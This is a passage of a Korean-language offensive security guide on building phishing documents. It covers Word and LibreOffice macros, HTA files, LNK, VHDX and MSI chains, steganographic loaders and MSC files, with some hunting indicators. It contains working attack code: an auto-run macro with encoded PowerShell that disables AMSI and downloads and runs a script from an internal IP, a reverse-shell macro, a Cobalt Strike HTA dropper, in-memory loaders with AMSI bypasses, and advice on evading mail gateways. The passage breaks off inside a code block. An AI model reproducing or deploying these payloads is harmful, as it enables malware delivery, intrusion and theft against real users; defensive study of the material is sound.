# <span class="translation-source-anchor" id="phishing-files--documents"></span>피싱 파일 및 문서

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="office-documents"></span>Office 문서

Microsoft Word는 파일을 열기 전에 파일 데이터를 검증합니다. 검증은 OfficeOpenXML 표준에 따라 데이터 구조를 식별하는 방식으로 수행됩니다. 데이터 구조 식별 중 오류가 발생하면 분석 대상 파일이 열리지 않습니다.

일반적으로 매크로가 포함된 Word 파일은 `.docm` 확장자를 사용합니다. 하지만 파일 확장자를 변경해 파일 이름을 바꾸더라도 매크로 실행 기능은 유지할 수 있습니다.\
예를 들어 RTF 파일은 설계상 매크로를 지원하지 않지만, DOCM 파일의 확장자를 RTF로 바꾸면 Microsoft Word에서 처리되며 매크로를 실행할 수 있습니다.\
Microsoft Office 제품군의 모든 소프트웨어(Excel, PowerPoint 등)에 동일한 내부 구조와 메커니즘이 적용됩니다.

다음 명령을 사용하면 일부 Office 프로그램에서 어떤 확장자의 파일이 실행되는지 확인할 수 있습니다.

```bash
assoc | findstr /i "word excel powerp"
```

매크로가 포함된 원격 템플릿을 참조하는 DOCX 파일(파일 –옵션 –추가 기능 –관리: 템플릿 –이동)도 매크로를 “실행”할 수 있습니다.

### <span class="translation-source-anchor" id="external-image-load"></span>외부 이미지 로드

이동: _삽입 --> 빠른 문서 요소 --> 필드_\
_**범주**: 링크 및 참조, **필드 이름**: includePicture, **파일 이름 또는 URL**:_ http://<ip>/whatever

![Office 문서 - 외부 이미지 로드: 이동: 삽입 -- 빠른 문서 요소 -- 필드](<../../images/image (155).png>)

문서를 직접 만드는 대신 받은 문서를 분석하려면 [VBA 매크로 분석: 정크 코드와 UserForm](../basic-forensic-methodology/specific-software-file-type-tricks/office-file-analysis.md#vba-macro-analysis-junk-code-and-userforms)을 참조하세요.

### <span class="translation-source-anchor" id="macros-backdoor"></span>매크로 백도어

매크로를 사용하면 문서에서 임의의 코드를 실행할 수 있습니다.

#### <span class="translation-source-anchor" id="autoload-functions"></span>자동 로드 함수

이러한 함수가 흔할수록 백신 프로그램에 탐지될 가능성이 높습니다.

- AutoOpen()
- Document_Open()

#### <span class="translation-source-anchor" id="macros-code-examples"></span>매크로 코드 예제

```vba
Sub AutoOpen()
    CreateObject("WScript.Shell").Exec ("powershell.exe -nop -Windowstyle hidden -ep bypass -enc JABhACAAPQAgACcAUwB5AHMAdABlAG0ALgBNAGEAbgBhAGcAZQBtAGUAbgB0AC4AQQB1AHQAbwBtAGEAdABpAG8AbgAuAEEAJwA7ACQAYgAgAD0AIAAnAG0AcwAnADsAJAB1ACAAPQAgACcAVQB0AGkAbABzACcACgAkAGEAcwBzAGUAbQBiAGwAeQAgAD0AIABbAFIAZQBmAF0ALgBBAHMAcwBlAG0AYgBsAHkALgBHAGUAdABUAHkAcABlACgAKAAnAHsAMAB9AHsAMQB9AGkAewAyAH0AJwAgAC0AZgAgACQAYQAsACQAYgAsACQAdQApACkAOwAKACQAZgBpAGUAbABkACAAPQAgACQAYQBzAHMAZQBtAGIAbAB5AC4ARwBlAHQARgBpAGUAbABkACgAKAAnAGEAewAwAH0AaQBJAG4AaQB0AEYAYQBpAGwAZQBkACcAIAAtAGYAIAAkAGIAKQAsACcATgBvAG4AUAB1AGIAbABpAGMALABTAHQAYQB0AGkAYwAnACkAOwAKACQAZgBpAGUAbABkAC4AUwBlAHQAVgBhAGwAdQBlACgAJABuAHUAbABsACwAJAB0AHIAdQBlACkAOwAKAEkARQBYACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADkAMgAuADEANgA4AC4AMQAwAC4AMQAxAC8AaQBwAHMALgBwAHMAMQAnACkACgA=")
End Sub
```

```vba
Sub AutoOpen()

  Dim Shell As Object
  Set Shell = CreateObject("wscript.shell")
  Shell.Run "calc"

End Sub
```

```vba
Dim author As String
author = oWB.BuiltinDocumentProperties("Author")
With objWshell1.Exec("powershell.exe -nop -Windowsstyle hidden -Command-")
 .StdIn.WriteLine author
 .StdIn.WriteBlackLines 1
```

```vba
Dim proc As Object
Set proc = GetObject("winmgmts:\\.\root\cimv2:Win32_Process")
proc.Create "powershell <beacon line generated>
```

#### <span class="translation-source-anchor" id="excel-workbook_open-with-payload-fragments-in-cells"></span>셀에 페이로드 조각이 들어 있는 Excel `Workbook_Open`

`.xlsm` 매크로는 VBA 소스에 넣는 대신 워크시트 셀에 인코딩된 실행 파일을 저장할 수 있습니다. 보고된 사례에서 `Workbook_Open`은 빈 셀이 나올 때까지 `Sheets("Sheet 1").Range("D11")`부터 Base64 문자열을 이어 붙이고, 이를 디코딩해 `%ProgramData%` 아래에 기록한 다음 실행하는 루틴을 호출합니다. 매크로가 실행되도록 허용하거나 자동 실행되도록 설정해야 합니다. 발췌문에는 셀에서 데이터를 재구성하는 부분만 나와 있으며, 디코딩 및 파일 쓰기 도우미는 포함되어 있지 않습니다.<sup>[[17]](#references)[[18]](#references)</sup>

```vba
Set payload_range = Sheets("Sheet 1").Range("D11")
Do While payload_range.Value <> ""
    base64_payload = base64_payload & payload_range.Value
    Set payload_range = payload_range.Offset(1, 0)
Loop
```

보고된 루틴은 `Dir(payload) = ""`일 때만 파일을 쓰고 실행합니다. 해당 경로가 이미 있으면 이후에 열 때는 두 작업을 모두 건너뜁니다.<sup>[[17]](#references)</sup>

#### <span class="translation-source-anchor" id="manually-remove-metadata"></span>메타데이터 수동 제거

**파일 > 정보 > 문서 검사 > 문서 검사**로 이동하면 문서 검사기가 열립니다. **문서 속성 및 개인 정보** 옆의 **검사**를 클릭한 다음 **모두 제거**를 클릭합니다.

#### <span class="translation-source-anchor" id="doc-extension"></span>문서 확장자

완료되면 **파일 형식** 드롭다운을 선택하고 형식을 **`.docx`** 에서 **Word 97-2003 `.doc`** 로 변경합니다.\
이렇게 하는 이유는 **`.docx` 파일에는 매크로를 저장할 수 없고** , 매크로 사용이 가능한 **`.docm`** 확장자에는 **부정적인 인식**이 **있기** 때문입니다(예: 미리보기 아이콘에 큰 `!` 표시가 있고 일부 웹/이메일 게이트웨이는 해당 파일을 완전히 차단합니다). 따라서 이 **레거시 `.doc` 확장자가 가장 적절한 절충안**입니다.

#### <span class="translation-source-anchor" id="malicious-macros-generators"></span>악성 매크로 생성 도구

- macOS
  - [**macphish**](https://github.com/cldrn/macphish)
  - [**Mythic 매크로 생성기**](https://github.com/cedowens/Mythic-Macro-Generator)

## <span class="translation-source-anchor" id="libreoffice-odt-auto-run-macros-basic"></span>LibreOffice ODT 자동 실행 매크로(Basic)

LibreOffice Writer 문서에는 Basic 매크로를 포함할 수 있으며, 매크로를 **문서 열기** 이벤트에 연결하면 파일을 열 때 자동으로 실행됩니다(도구 → 사용자 지정 → 이벤트 → 문서 열기 → 매크로…).<sup>[[1]](#references)</sup> 간단한 리버스 셸 매크로는 다음과 같습니다:

```vb
Sub Shell
    Shell("cmd /c powershell -enc BASE64_PAYLOAD"""")
End Sub
```

문자열 안의 따옴표가 두 번 반복된 부분(`""`)에 유의하세요. LibreOffice Basic에서는 리터럴 따옴표를 이스케이프하는 데 이를 사용하므로 `...==""")`로 끝나는 페이로드는 내부 명령과 Shell 인수의 따옴표가 모두 균형을 이룹니다.

전달 팁:

- `.odt`로 저장하고 매크로를 문서 이벤트에 연결하면 문서를 열 때 바로 실행됩니다.
- `swaks`로 이메일을 보낼 때는 `--attach @resume.odt`를 사용하세요(`@`는 필수이며, 파일 이름 문자열이 아니라 파일 바이트가 첨부 파일로 전송됩니다). 유효성 검사 없이 임의의 `RCPT TO` 수신자를 허용하는 SMTP 서버를 악용할 때 특히 중요합니다.

## <span class="translation-source-anchor" id="hta-files"></span>HTA 파일

HTA는 **HTML과 스크립트 언어(예: VBScript 및 JScript)를 결합한** Windows 프로그램입니다. 사용자 인터페이스를 생성하며, 브라우저 보안 모델의 제약 없이 "완전히 신뢰된" 애플리케이션으로 실행됩니다.

HTA는 **`mshta.exe`** 를 사용해 실행되며, 일반적으로 **Internet Explorer**와 함께 **설치**되므로 **`mshta`는 IE에 의존합니다**. 따라서 IE가 제거된 경우 HTA를 실행할 수 없습니다.

```html
<--! Basic HTA Execution -->
<html>
  <head>
    <title>Hello World</title>
  </head>
  <body>
    <h2>Hello World</h2>
    <p>This is an HTA...</p>
  </body>

  <script language="VBScript">
    Function Pwn()
      Set shell = CreateObject("wscript.Shell")
      shell.run "calc"
    End Function

    Pwn
  </script>
</html>
```

```html
<--! Cobal Strike generated HTA without shellcode -->
<script language="VBScript">
  Function var_func()
  	var_shellcode = "<shellcode>"

  	Dim var_obj
  	Set var_obj = CreateObject("Scripting.FileSystemObject")
  	Dim var_stream
  	Dim var_tempdir
  	Dim var_tempexe
  	Dim var_basedir
  	Set var_tempdir = var_obj.GetSpecialFolder(2)
  	var_basedir = var_tempdir & "\" & var_obj.GetTempName()
  	var_obj.CreateFolder(var_basedir)
  	var_tempexe = var_basedir & "\" & "evil.exe"
  	Set var_stream = var_obj.CreateTextFile(var_tempexe, true , false)
  	For i = 1 to Len(var_shellcode) Step 2
  	    var_stream.Write Chr(CLng("&H" & Mid(var_shellcode,i,2)))
  	Next
  	var_stream.Close
  	Dim var_shell
  	Set var_shell = CreateObject("Wscript.Shell")
  	var_shell.run var_tempexe, 0, true
  	var_obj.DeleteFile(var_tempexe)
  	var_obj.DeleteFolder(var_basedir)
  End Function

  var_func
  self.close
</script>
```

## <span class="translation-source-anchor" id="fake-attachment-cards-in-html-email"></span>HTML 이메일의 가짜 첨부 파일 카드

HTML 이메일에는 실제 첨부 파일을 넣는 대신 서비스 제공업체의 기본 첨부 파일 미리보기 카드를 흉내 낼 수 있습니다. Talos는 Base64로 인코딩된 인라인 PNG MIME 파트 네 개로 재구성한 Gmail 카드를 관찰했습니다. 카드 전체를 하나의 앵커로 감쌌으며, `?m=<target-id>`의 수신자 값을 통해 수신자별 추적이 가능했습니다. 링크는 `http://`나 `https://` 대신 `//`로 시작했습니다. 브라우저는 이 프로토콜 상대 형식을 해석하지만, 완전한 URL만 찾는 URL 추출기는 이를 놓칠 수 있습니다.<sup>[[11]](#references)</sup>

분석할 때는 렌더링된 첨부 파일 목록을 그대로 믿지 말고 원시 MIME을 확인하세요. 인라인 이미지 파트가 어떻게 시각적 카드를 구성하는지 재구성하고, 카드를 감싸는 앵커를 식별한 뒤 URL을 추출하기 전에 프로토콜 상대 형식의 `href` 값을 정규화하세요.<sup>[[11]](#references)</sup>

봉투/헤더 발신자 스푸핑 및 DMARC 정렬 테스트는 [SMTP 메일 스푸핑 대응책](../../network-services-pentesting/pentesting-smtp/index.html#spf-pass-with-an-unaligned-visible-sender)을 참조하세요.

## <span class="translation-source-anchor" id="forcing-ntlm-authentication"></span>NTLM 인증 강제하기

**원격으로 NTLM 인증을 강제하는** 방법은 여러 가지가 있습니다. 예를 들어 사용자가 접근할 이메일이나 HTML에 **보이지 않는 이미지**를 추가할 수 있습니다(HTTP 중간자 공격도 가능할까요?). 또는 **폴더를 열기만 해도** **인증**이 **트리거되는** **파일의 주소를** 피해자에게 보낼 수도 있습니다.

**다음 페이지에서 이러한 아이디어와 더 많은 내용을 확인하세요:**


{{#ref}}
../../windows-hardening/active-directory-methodology/printers-spooler-service-abuse.md
{{#endref}}


{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>NTLM 릴레이

해시나 인증 정보를 훔치는 것뿐 아니라 **NTLM 릴레이 공격을 수행할 수도** 있다는 점을 잊지 마세요:

- [**NTLM 릴레이 공격**](../pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#ntlm-relay-attack)
- [**AD CS ESC8(NTLM 릴레이를 이용한 인증서 공격)**](../../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8)

## <span class="translation-source-anchor" id="lnk-to-ftpexe-local-command-staging"></span>LNK를 이용한 `ftp.exe` 로컬 명령 스테이징

바로 가기는 이미지 확장자로 위장한 텍스트 명령 파일을 사용해 `ftp.exe -s:icon.ico`를 시작할 수 있습니다.<sup>[[12]](#references)</sup> `-s:` 옵션은 로컬 FTP 명령을 읽습니다. Windows 8 이상에서는 해당 파일은 UTF-8로 인코딩되어 있어야 합니다.<sup>[[13]](#references)</sup> `!`로 시작하는 줄은 FTP 서버에 명령을 보내지 않고 `cmd /c`를 통해 로컬 명령을 실행합니다. 이 로컬 실행 경로에서는 FTP 연결이 필요하지 않습니다.<sup>[[14]](#references)</sup> 보고된 공격 흐름에서 FTP 스크립트는 두 번째 명령 파일에 도달했습니다. `!` 줄 전체가 중요합니다. `!more res.ico`만 사용하면 파일이 표시되지만, 파이프를 `cmd`로 연결하면 파일 내용이 실행됩니다.<sup>[[12]](#references)[[14]](#references)</sup>

같은 공격 흐름에서는 업데이트할 때마다 새 실행 파일을 설치하는 대신, 쓰기 가능한 명령 파일을 다시 읽는 예약 작업을 사용했습니다. 작업 동작은 `conhost --headless cmd /c more C:\Users\Public\Music\err.log|cmd`였으며, 파일에는 실행 시 명령을 가져오는 명령이 들어 있었습니다. 관련 변형에서는 예약된 실행 전에 대체 명령 파일을 다운로드했습니다. 작업이 실행될 때 파일이 존재하고 읽을 수 있어야 합니다. `conhost`는 작업을 구성된 사용자 토큰보다 높은 권한으로 실행하지 않습니다.<sup>[[12]](#references)</sup> 작업 동작 방식은 [예약 작업 실행](../../windows-hardening/lateral-movement/atexec.md)을 참조하세요.

## <span class="translation-source-anchor" id="vhdx-shortcut-with-hidden-msi-and-decoy-document"></span>숨겨진 MSI와 미끼 문서가 포함된 VHDX 바로 가기

마운트된 VHDX는 눈에 보이는 LNK를 표시하면서 같은 볼륨에 MSI와 미끼 스프레드시트를 숨길 수 있습니다. 보고된 공격 흐름에서 LNK는 `cmd.exe /c Visa_Details.msi & Attachment-2.xls`를 사용했습니다. `&` 구분자는 설치 프로그램 명령이 실패하더라도 미끼 파일을 엽니다. 문서가 열렸다고 해서 설치가 성공한 것은 아닙니다. 이는 [MSI 사용자 지정 작업 실행](../../windows-hardening/windows-local-privilege-escalation/create-msi-with-wix.md)의 전달 방식 변형이지, 그 자체로 MSI 권한 상승을 의미하지는 않습니다.<sup>[[12]](#references)</sup>

이 MSI에서 `CustomAction.Type` **194**는 `Binary` 테이블에 저장된 EXE(**2**)와 반환 코드 무시(**64**) 및 비동기(**128**) 플래그를 결합합니다. **64 + 128** 조합에서는 Windows Installer가 EXE 종료를 기다리지 않습니다. 128 플래그만 있으면 시퀀스가 끝날 때까지 기다립니다.<sup>[[15]](#references)[[16]](#references)</sup> 이 포함된 EXE에 실행을 귀속하기 전에 작업의 `Source`를 `Binary` 테이블과 대조하고 `InstallExecuteSequence`에서의 배치를 확인하세요. 그 포함된 EXE에 실행을 귀속하기 전에 확인하세요.<sup>[[12]](#references)[[15]](#references)</sup> [WebDAV UNC 경로로 원격 MSI를 전달할 수](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-msi-from-a-webdav-unc-path) 있지만, 이는 진입점이 다릅니다.

## <span class="translation-source-anchor" id="lnk-loaders--zip-embedded-payloads-fileless-chain"></span>LNK 로더 + ZIP 내장 페이로드(파일리스 체인)

매우 효과적인 캠페인은 합법적인 미끼 문서 두 개(PDF/DOCX)와 악성 .lnk가 들어 있는 ZIP 파일을 전달합니다. 실제 PowerShell 로더는 ZIP의 원시 바이트에서 고유한 마커 뒤에 저장되어 있으며, .lnk가 이를 추출해 메모리에서만 실행합니다.<sup>[[2]](#references)</sup>

.lnk PowerShell 원라이너의 일반적인 실행 흐름:

1) 일반적인 경로에서 원본 ZIP을 찾습니다. Desktop, Downloads, Documents, %TEMP%, %ProgramData%, 현재 작업 디렉터리의 상위 폴더입니다.
2) ZIP 바이트를 읽고 하드코딩된 마커(예: xFIQCV)를 찾습니다. 마커 뒤의 모든 내용이 내장된 PowerShell 페이로드입니다.
3) ZIP을 %ProgramData%로 복사해 그곳에 압축을 푼 다음, 정상적인 파일처럼 보이도록 미끼 .docx를 엽니다.
4) 현재 프로세스에서 AMSI 우회: `[System.Management.Automation.AmsiUtils]::amsiInitFailed = $true`
5) 다음 단계의 난독화를 해제하고(예: 모든 # 문자 제거) 메모리에서 실행합니다.

내장된 다음 단계를 추출해 실행하는 PowerShell 기본 예제:

```powershell
$marker   = [Text.Encoding]::ASCII.GetBytes('xFIQCV')
$paths    = @(
  "$env:USERPROFILE\Desktop", "$env:USERPROFILE\Downloads", "$env:USERPROFILE\Documents",
  "$env:TEMP", "$env:ProgramData", (Get-Location).Path, (Get-Item '..').FullName
)
$zip = Get-ChildItem -Path $paths -Filter *.zip -ErrorAction SilentlyContinue -Recurse | Sort-Object LastWriteTime -Descending | Select-Object -First 1
if(-not $zip){ return }
$bytes = [IO.File]::ReadAllBytes($zip.FullName)
$idx   = [System.MemoryExtensions]::IndexOf($bytes, $marker)
if($idx -lt 0){ return }
$stage = $bytes[($idx + $marker.Length) .. ($bytes.Length-1)]
$code  = [Text.Encoding]::UTF8.GetString($stage) -replace '#',''
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
Invoke-Expression $code
```

참고
- 전달 과정에서는 평판이 좋은 PaaS 하위 도메인(예: *.herokuapp.com)을 악용하는 경우가 많으며, 페이로드 전달에 조건을 걸기도 합니다(IP/UA에 따라 무해한 ZIP을 제공).
- 다음 단계에서는 base64/XOR 셸코드를 복호화한 뒤, 디스크에 남는 흔적을 최소화하기 위해 Reflection.Emit + VirtualAlloc을 통해 실행하는 경우가 많습니다.

같은 체인에서 사용되는 지속성 유지 기법
- Microsoft Web Browser 컨트롤의 COM TypeLib 하이재킹을 통해 IE/Explorer 또는 해당 컨트롤을 포함하는 앱이 페이로드를 자동으로 다시 실행하도록 합니다.<sup>[[2]](#references)[[4]](#references)</sup> 자세한 내용과 바로 사용할 수 있는 명령은 여기에서 확인하세요:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/com-hijacking.md
{{#endref}}

Hunting/IOCs
- 아카이브 데이터 뒤에 ASCII 마커 문자열(예: xFIQCV)을 덧붙인 ZIP 파일.
- 상위 폴더와 사용자 폴더를 검색해 ZIP을 찾고 미끼 문서를 여는 .lnk.
- `[System.Management.Automation.AmsiUtils]::amsiInitFailed`를 통한 AMSI 변조.
- 신뢰할 수 있는 PaaS 도메인에 호스팅된 링크로 끝나는 장기간 이어지는 업무 관련 대화 스레드.

## <span class="translation-source-anchor" id="lnk-decoy-first-staging--scheduled-task-persistence--trusted-cpl-side-loading"></span>미끼를 먼저 보여 주는 LNK 스테이징 → 예약 작업을 통한 지속성 유지 → 신뢰할 수 있는 CPL 사이드로딩

반복해서 관찰되는 또 다른 패턴은 **문서를 가장한 `.lnk`** 가 무해한 미끼를 즉시 열면서 백그라운드에서 실제 체인을 준비하는 방식입니다.<sup>[[3]](#references)</sup>

관찰된 워크플로:
1. 바로 가기는 **PDF인 것처럼 가장**하고 `conhost.exe` 또는 유사한 프록시를 사용해 난독화된 PowerShell 다운로더를 실행합니다.
2. PowerShell은 눈에 띄는 토큰(`iw''r`, `g''c''i`, `r''e''n`, `c''p''i`, `&(g''cm sch*)`)을 분할해, `iwr`, `gci`, `ren`, `cpi` 또는 `schtasks`를 찾는 단순한 탐지를 회피합니다.
3. 스테이저는 **먼저 미끼 문서를 다운로드**해 피해자에게 보여 준 다음, 백그라운드에서 악성 파일을 재구성합니다.
4. 페이로드는 **정크 확장자**로 저장한 뒤 채움 문자를 제거해 이름을 바꿔, 눈에 띄는 `.exe` / `.cpl` 아티팩트의 출현을 늦출 수 있습니다.
5. 사용자가 쓰기 가능한 경로의 신뢰할 수 있는 호스트 바이너리를 실행하는 **분 단위 예약 작업**으로 지속성을 확보합니다.

이 패턴에서 찾아볼 만한 최소한의 단서는 다음과 같습니다.

```powershell
# Suspicious split-token PowerShell seen in LNK chains
iw''r
r''e''n
&(g''cm sch*) /create /Sc minute /tn GoogleErrorReport /tr "$env:PUBLIC\Fondue"
```

인식해야 할 유용한 스테이징 구조는 다음과 같습니다.
- `C:\Users\Public\<decoy>.pdf`
- `C:\Users\Public\<trusted>.exe`
- `C:\Users\Public\<malicious>.cpl` 또는 `.dll`
- `C:\Windows\Tasks\<blob>.dat`

### <span class="translation-source-anchor" id="why-the-second-stage-is-stealthy"></span>두 번째 단계가 은밀한 이유

Rapid7 사례 연구에서 예약 작업은 `C:\Users\Public\`에 있는 **`Fondue.exe`** 를 반복적으로 실행했습니다. **`APPWIZ.cpl`** 을 그 옆에 배치하고 **`RunFODW`** 를 내보내도록 했기 때문에, 신뢰할 수 있는 Microsoft 바이너리는 정식 시스템 사본 대신 공격자의 CPL을 사이드로드했습니다.

그런 다음 CPL은 다음 작업을 수행합니다.
- `C:\Windows\Tasks\editor.dat`에서 **AES-256-CBC** blob을 읽습니다.
- **Windows CNG / `bcrypt.dll`** 을 통해 이를 복호화합니다.
- 실행 가능한 메모리를 할당하고 복호화된 셸코드를 복사합니다.
- 셸코드 포인터를 **`EnumUILanguagesW`** 의 콜백으로 전달해 간접 실행합니다.

마지막 단계는 별도로 추적할 가치가 있습니다. 악성코드는 직접적인 `((void(*)())buf)()` 점프를 피하고, 대신 **콜백을 받는 정상적인 WinAPI**를 악용해 실행 흐름을 넘기는 경우가 많습니다.

이 캠페인에서 복호화된 페이로드는 **Donut** 셸코드였으며, 이어서 최종 PE를 메모리에서 완전히 매핑하고 실행을 넘기기 전에 현재 프로세스의 **AMSI/WLDP/ETW**를 패치했습니다. 사이드로딩 및 메모리 상주 후처리에 관한 자세한 내용은 다음을 참조하세요.

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/dll-hijacking/README.md
{{#endref}}

{{#ref}}
../../windows-hardening/av-bypass.md
{{#endref}}

실전 추적에 유용한 단서는 다음과 같습니다.
- `.lnk`가 `powershell.exe` 또는 `conhost.exe`를 실행한 뒤 눈에 보이는 미끼 문서가 나타납니다.
- **`C:\Users\Public\`** 로 짧은 시간 동안 파일을 다운로드한 뒤, 의미 없는 확장자에서 즉시 이름을 변경합니다.
- `GoogleErrorReport` 같은 평범한 이름의 예약 작업이 **사용자가 쓰기 가능한 디렉터리**에서 실행됩니다.
- 신뢰할 수 있는 바이너리가 동일한 비시스템 디렉터리에서 **`.cpl` / `.dll`** 파일을 로드합니다.
- **`C:\Windows\Tasks\`** 아래에 Base64 텍스트 blob을 기록한 다음, 사이드로드된 모듈이 이를 읽습니다.

로컬 CPL 사이드로딩 대신 애플릿을 직접 원격으로 로드하려면 [WebDAV를 통한 제어판 애플릿](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-control-panel-applets-over-webdav)을 참조하세요.

## <span class="translation-source-anchor" id="steganography-delimited-payloads-in-images-powershell-stager"></span>이미지에 스테가노그래피 구분자로 숨긴 페이로드(PowerShell 스테이저)

최근 로더 체인은 난독화된 JavaScript/VBS를 전달해 이를 디코딩하고 Base64 PowerShell 스테이저를 실행합니다. 이 스테이저는 이미지(대개 GIF)를 다운로드합니다. 이미지에는 고유한 시작/끝 마커 사이에 일반 텍스트로 숨겨진 Base64 인코딩 .NET DLL이 들어 있습니다. 스크립트는 이러한 구분자를 검색하고(실제 사례에서 확인된 예: «<<sudo_png>> … <<sudo_odt>>>»), 그 사이의 텍스트를 추출해 Base64를 바이트로 디코딩한 다음, 어셈블리를 메모리에 로드하고 C2 URL과 함께 알려진 진입 메서드를 호출합니다.<sup>[[5]](#references)</sup>

워크플로
- 1단계: 보관 파일에 포함된 JS/VBS 드로퍼 → 내장된 Base64 디코딩 → -nop -w hidden -ep bypass 옵션으로 PowerShell 스테이저 실행.
- 2단계: PowerShell 스테이저 → 이미지 다운로드, 마커로 구분된 Base64 추출, .NET DLL을 메모리에 로드하고 C2 URL과 옵션을 전달해 해당 메서드(예: VAI) 호출.
- 3단계: 로더가 최종 페이로드를 가져온 뒤, 일반적으로 신뢰할 수 있는 바이너리(주로 MSBuild.exe)에 프로세스 홀로잉으로 주입합니다.<sup>[[7]](#references)[[8]](#references)</sup> 프로세스 홀로잉 및 신뢰할 수 있는 유틸리티를 통한 프록시 실행에 대한 자세한 내용은 여기에서 확인하세요:

{{#ref}}
../../reversing/common-api-used-in-malware.md
{{#endref}}

이미지에서 DLL을 추출하고 .NET 메서드를 메모리에서 호출하는 PowerShell 예시:

<details>
<summary>PowerShell 스테가노그래피 페이로드 추출기 및 로더</summary>

```powershell
# Download the carrier image and extract a Base64 DLL between custom markers, then load and invoke it in-memory
param(
  [string]$Url    = 'https://example.com/payload.gif',
  [string]$StartM = '<<sudo_png>>',
  [string]$EndM   = '<<sudo_odt>>',
  [string]$EntryType = 'Loader',
  [string]$EntryMeth = 'VAI',
  [string]$C2    = 'https://c2.example/payload'
)
$img = (New-Object Net.WebClient).DownloadString($Url)
$start = $img.IndexOf($StartM)
$end   = $img.IndexOf($EndM)
if($start -lt 0 -or $end -lt 0 -or $end -le $start){ throw 'markers not found' }
$b64 = $img.Substring($start + $StartM.Length, $end - ($start + $StartM.Length))
$bytes = [Convert]::FromBase64String($b64)
$asm = [Reflection.Assembly]::Load($bytes)
$type = $asm.GetType($EntryType)
$method = $type.GetMethod($EntryMeth, [Reflection.BindingFlags] 'Public,Static,NonPublic')
$null = $method.Invoke($null, @($C2, $env:PROCESSOR_ARCHITECTURE))
```

</details>

참고
- 이는 ATT&CK T1027.003(스테가노그래피/마커 은닉)에 해당합니다.<sup>[[6]](#references)</sup> 캠페인마다 마커가 다릅니다.
- 어셈블리를 로드하기 전에 AMSI/ETW 우회와 문자열 난독화 해제를 적용하는 경우가 많습니다.
- 헌팅: 다운로드한 이미지에서 알려진 구분자를 검색하고, 이미지에 접근한 직후 Base64 블롭을 디코딩하는 PowerShell을 식별합니다.

스테가노그래피 도구 및 추출 기법도 참조하세요:

{{#ref}}
../../stego/workflow/README.md#quick-triage-checklist
{{#endref}}

## <span class="translation-source-anchor" id="jsvbs-droppers--base64-powershell-staging"></span>JS/VBS 드로퍼 → Base64 PowerShell 스테이징

반복적으로 등장하는 초기 단계는 보관 파일에 포함되어 전달되는 작고 난독화가 심한 `.js` 또는 `.vbs` 파일입니다. 유일한 목적은 내장된 Base64 문자열을 디코딩하고 `-nop -w hidden -ep bypass` 옵션으로 PowerShell을 실행해 HTTPS를 통해 다음 단계를 시작하는 것입니다.<sup>[[5]](#references)</sup>

개략적인 기본 로직:
- 자기 파일의 내용 읽기
- 잡음 문자열 사이에 있는 Base64 블롭 찾기
- ASCII PowerShell로 디코딩
- `wscript.exe`/`cscript.exe`에서 `powershell.exe`를 호출해 실행

헌팅 단서
- 명령줄에 `-enc`/`FromBase64String`이 포함된 상태로 `powershell.exe`를 실행하는 보관 파일 첨부 JS/VBS.
- 사용자 임시 경로에서 `wscript.exe`가 `powershell.exe -nop -w hidden`을 실행.

## <span class="translation-source-anchor" id="msc-documents-as-execution-containers-grimresource"></span>실행 컨테이너로 사용되는 MSC 문서(GrimResource)

Microsoft Management Console 파일(`.msc`)은 일반적으로 `mmc.exe`로 여는 XML 콘솔 정의 파일입니다. **GrimResource**는 오래된 XSS 취약 요소가 포함된 `apds.dll` 리소스를 가리키는 `StringTable` 참조를 악용해, 사용자가 조작된 콘솔을 열면 `mmc.exe` 내부에서 JavaScript가 실행되도록 합니다. 관찰된 샘플은 `transformNode` 기반 난독화와 **DotNetToJScript**를 결합해 일반적인 Office 매크로 경로를 거치지 않고 .NET 페이로드를 인스턴스화했습니다.<sup>[[9]](#references)</sup>

정적 초기 분석에서는 신뢰할 수 없는 MSC 파일을 텍스트로 취급하고 **절대** 더블클릭하지 마세요.<sup>[[9]](#references)</sup>

```bash
file lure.msc
xmllint --format lure.msc > lure.formatted.xml
grep -Eina 'apds\.dll|res://|StringTable|transformNode|ActiveXObject|FromBase64String' lure.formatted.xml
strings -el lure.msc | grep -Ei 'powershell|cmd\.exe|http|base64'
```

주요 런타임 분석 지표로는 `mmc.exe`가 CLR 또는 스크립트 구성 요소를 로드하거나, 네트워크 연결을 생성하거나, `powershell.exe`, `cmd.exe`, `wscript.exe`, `cscript.exe`, `mshta.exe`, `rundll32.exe` 또는 예상치 못한 실행 파일을 생성하는 경우가 있습니다. 이 형식은 정상적으로 사용되므로, 모든 MSC를 차단하는 대신 탐지 시 **출처 + 의심스러운 XML/스크립트 콘텐츠 + `mmc.exe` 동작**을 상호 연관 지어야 합니다.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="pdfqr-redirectors-and-payload-gating"></span>PDF/QR 리디렉터 및 페이로드 전달 제어

PDF는 악용 취약점이 없어도 충분히 공격에 활용될 수 있습니다. 최근 캠페인에서는 무해해 보이는 문서에 **QR 코드나 일반 링크**를 넣어 브라우저 세션을 메일 보안 제어에서 벗어나게 한 뒤, 수신자 주소를 이용해 목적지를 개인화합니다. Microsoft는 QR URL이 수신자마다 고유하고 RaccoonO365 자격 증명 탈취 인프라로 연결되는 2025년 PDF를 문서화했습니다. 또 다른 공격 체인에서는 IP/환경 기반 필터링을 적용해 특정 방문자에게는 JavaScript/MSI 경로를 제공하고, 스캐너나 허용되지 않은 클라이언트에는 무해한 PDF를 반환했습니다.<sup>[[10]](#references)</sup>

PDF의 두 가지 동작과 렌더링된 QR 코드를 모두 분석하세요. QR은 추출 가능한 이미지로 저장된 것이 아니라 벡터 그래픽으로 그려졌을 수 있으므로, 포함된 이미지를 추출하는 동시에 모든 페이지를 래스터화하세요:

```bash
